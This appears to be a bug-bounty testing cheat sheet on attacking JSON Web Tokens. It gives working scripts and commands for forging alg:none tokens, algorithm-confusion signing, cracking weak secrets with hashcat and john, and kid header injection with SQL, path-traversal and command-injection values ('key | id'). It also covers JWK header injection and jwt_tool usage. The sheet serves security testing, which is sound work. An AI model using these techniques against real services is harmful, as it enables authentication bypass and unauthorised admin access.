# Hunt: JWT Security Testing

## JWT Structure

```
HEADER.PAYLOAD.SIGNATURE
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIiwicm9sZSI6InVzZXIifQ.SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c
```

**Decode any JWT:**
```bash
echo "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9" | base64 -d
# → {"alg":"HS256","typ":"JWT"}
```

## Attack 1: Algorithm None (alg:none)

**Vulnerability**: Server accepts unsigned tokens.

```bash
# 1. Decode header
HEADER=$(echo '{"alg":"none","typ":"JWT"}' | python3 -c "import base64,sys; print(base64.urlsafe_b64encode(sys.stdin.buffer.read()).decode().rstrip('='))")

# 2. Modify payload (e.g., change role to admin)
PAYLOAD=$(echo '{"sub":"1234","role":"admin","exp":9999999999}' | python3 -c "import base64,sys; print(base64.urlsafe_b64encode(sys.stdin.buffer.read()).decode().rstrip('='))")

# 3. No signature
TOKEN="${HEADER}.${PAYLOAD}."

# Test
curl https://api.target.com/admin \
  -H "Authorization: Bearer $TOKEN"
```

## Attack 2: HS256 → RS256 Algorithm Confusion

**Vulnerability**: Server uses RS256 (asymmetric), attacker switches to HS256 and signs with public key.

```python
import jwt

# Get public key from server (often at /jwks.json or /.well-known/jwks.json)
# Save as public.pem

with open('public.pem', 'r') as f:
    public_key = f.read()

# Forge token signed with public key as HMAC secret
payload = {"sub": "1234", "role": "admin", "exp": 9999999999}
forged = jwt.encode(payload, public_key, algorithm='HS256')
print(forged)
```

## Attack 3: Weak Secret Brute Force

```bash
# Using hashcat
hashcat -a 0 -m 16500 jwt.txt /usr/share/wordlists/rockyou.txt

# Using jwt-cracker
jwt-cracker -t "FULL.JWT.TOKEN" -a "abcdefghijklmnopqrstuvwxyz" -l 5

# Using john
echo "FULL.JWT.TOKEN" > jwt.txt
john jwt.txt --wordlist=/usr/share/wordlists/rockyou.txt --format=HMAC-SHA256
```

Common weak secrets: `secret`, `password`, `123456`, `jwt_secret`, app name, company name

## Attack 4: kid Header Injection

**Vulnerability**: `kid` parameter used to look up signing key, not sanitized.

```bash
# SQLi in kid
{
  "alg": "HS256",
  "typ": "JWT",
  "kid": "' UNION SELECT 'attacker_secret' --"
}
# Sign with 'attacker_secret'

# Path traversal in kid (use known file content as key)
{
  "alg": "HS256",
  "kid": "/dev/null"
}
# Sign with empty string ("")

# Command injection in kid
{
  "alg": "HS256",
  "kid": "key | id"
}
```

## Attack 5: JWK Header Injection

**Vulnerability**: Server accepts public key embedded in token header.

```python
import json, base64
from cryptography.hazmat.primitives.asymmetric import rsa
from cryptography.hazmat.primitives import serialization

# Generate attacker RSA key pair
private_key = rsa.generate_private_key(public_exponent=65537, key_size=2048)
public_key = private_key.public_key()

# Get public key numbers
pub_numbers = public_key.public_key().public_numbers()
n = base64.urlsafe_b64encode(pub_numbers.n.to_bytes(256, 'big')).decode().rstrip('=')
e = base64.urlsafe_b64encode(pub_numbers.e.to_bytes(3, 'big')).decode().rstrip('=')

# Craft JWT header with embedded JWK
header = {
    "alg": "RS256",
    "typ": "JWT",
    "jwk": {
        "kty": "RSA",
        "n": n,
        "e": e
    }
}
# Sign with attacker private key
# Server verifies with attacker public key (from token) → accepts!
```

## Attack 6: JWT Disclosure

```bash
# Endpoints that may disclose JWTs
/.well-known/jwks.json
/oauth/jwks
/api/jwks
/auth/keys

# JWT in URL parameters (logs, Referer leakage)
# JWT in localStorage (accessible to XSS)
# JWT in cookies (check for HttpOnly, Secure flags)
```

## Tools

```bash
# jwt_tool — Swiss army knife for JWT testing
python3 jwt_tool.py TOKEN -t https://target.com/api -M at

# jwt_tool — specific attack
python3 jwt_tool.py TOKEN -X a    # alg:none
python3 jwt_tool.py TOKEN -X n    # null signature  
python3 jwt_tool.py TOKEN -X b    # bad key confuse
python3 jwt_tool.py TOKEN -C -d wordlist.txt  # crack

# Burp Extension: JWT Editor (by PortSwigger)
# Right-click any JWT → Attacks → all variants

# jwt.io — visual decoder/encoder
```

## Claim Manipulation (Without Breaking Signature)

```bash
# If signature not verified at all, just modify payload
# Change:
{"sub": "user123", "role": "user"}
# To:
{"sub": "admin", "role": "admin"}

# Test by using modified token (just base64-encode new payload)
```

## Severity Calibration

| Scenario | Severity |
|----------|----------|
| alg:none accepted → auth bypass | Critical |
| Algorithm confusion → admin access | Critical |
| Weak secret cracked → all tokens forgeable | Critical |
| kid injection → SQLi/path traversal | High-Critical |
| JWK injection → auth bypass | Critical |
| JWT in URL (Referer leakage) | Medium |
| Missing exp claim (tokens never expire) | Medium |
| JWT in localStorage (XSS accessible) | Low (requires XSS) |
